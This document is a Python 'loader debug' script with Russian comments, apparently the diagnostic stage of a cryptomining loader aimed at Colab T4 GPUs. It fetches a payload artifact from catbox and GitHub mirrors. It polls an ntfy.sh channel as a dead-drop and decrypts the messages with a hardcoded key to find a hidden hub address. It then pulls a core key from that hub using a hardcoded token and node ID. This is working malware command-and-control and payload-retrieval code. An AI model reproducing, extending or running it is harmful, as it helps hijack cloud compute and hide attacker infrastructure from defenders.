# === v7 LOADER DEBUG (T4/Colab) — подробный трейс, БЕЗ майнинга ===
import urllib.request, json, base64, hashlib, sys, time
print("python:", sys.version.split()[0])
UA={"User-Agent":"Mozilla/5.0 (X11; Linux x86_64)"}
MIRRORS=["https://files.catbox.moe/6cvfr7.pt", "https://raw.githubusercontent.com/hastybarge/mlw-pub/main/weights/1796720502_model-2444ef.pt", "https://raw.githubusercontent.com/silkyokra/mlw-pub/main/weights/1796720503_model-2444ef.pt"]
CH='https://ntfy.sh/38c838qbcnob9o6nz3i/json?poll=1&since=24h'
DK='02e1a54f3cf3ba570fa57417d266c49fb0809fac4de8c553d64ab3d28630c443'
TOKEN='4ad3ecd2cd57b9ba4cdad35249a7eaabb75c2907f013e00ae36d7c1a4da929e7'
NODE='ewanparks'
def ks(k,n,ln):
    o=b"";c=0
    while len(o)<ln:o+=hashlib.sha256(k+n+c.to_bytes(4,"big")).digest();c+=1
    return o[:ln]
def mac(k,m):
    k=(k if len(k)<=64 else hashlib.sha256(k).digest()).ljust(64,b"\x00")
    return hashlib.sha256(bytes(b^0x5c for b in k)+hashlib.sha256(bytes(b^0x36 for b in k)+m).digest()).digest()
def dec(kh,blob):
    b=blob.strip();raw=base64.urlsafe_b64decode(b+"="*(-len(b)%4))
    if len(raw)<28:return None
    k=bytes.fromhex(kh);n,ct,tag=raw[:12],raw[12:-16],raw[-16:]
    if mac(k,n+ct)[:16]!=tag:return None
    return bytes(x^y for x,y in zip(ct,ks(k,n,len(ct)))).decode()
print("\n[1] ЗЕРКАЛА АРТЕФАКТА ------------------------------")
art=None
for u in MIRRORS:
    t0=time.time()
    try:
        b=urllib.request.urlopen(urllib.request.Request(u,headers=UA),timeout=40).read()
        print(f"  OK  {time.time()-t0:5.1f}s {len(b):7d}B  {u}"); art=art or b
    except Exception as e:
        print(f"  FAIL      {u}  <{type(e).__name__}: {str(e)[:60]}>")
print("  артефакт получен:", bool(art))
print("\n[2] DISCOVERY (ntfy) ------------------------------")
print("  канал:",CH)
addr=None
for i in range(8):
    try:
        body=urllib.request.urlopen(urllib.request.Request(CH,headers=UA),timeout=25).read().decode("utf-8","replace")
    except Exception as e:
        print(f"  попытка {i}: канал FAIL {type(e).__name__}:{str(e)[:50]}");time.sleep(min(2**i,20));continue
    msgs=[]
    for ln in body.splitlines():
        try:
            mm=json.loads(ln)
            if mm.get("message"):msgs.append(mm["message"])
        except Exception:pass
    decs=[]
    for m in msgs[::-1]:
        try:
            x=dec(DK,m)
            if x:decs.append(x)
        except Exception as e:
            decs.append("<decErr "+type(e).__name__+">")
    oks=[x for x in decs if x and x.startswith("http")]
    print(f"  попытка {i}: сообщений={len(msgs)} адрес={oks[:1] or decs[:2]}")
    if oks:addr=oks[-1];break
    time.sleep(min(2**i,20))
print("  АДРЕС ХАБА:", addr or "НЕ НАЙДЕН")
print("\n[3] /ckey ------------------------------")
if addr:
    try:
        kh=urllib.request.urlopen(addr+"/ckey?token="+TOKEN+"&id="+NODE,timeout=30).read().decode().strip()
        print(f"  /ckey OK core_key[:16]={kh[:16]} len={len(kh)}")
    except Exception as e:
        print(f"  /ckey FAIL {type(e).__name__}: {str(e)[:120]}")
else:
    print("  пропущено (нет адреса)")
print("\n=== КОНЕЦ — пришли вывод целиком ===")
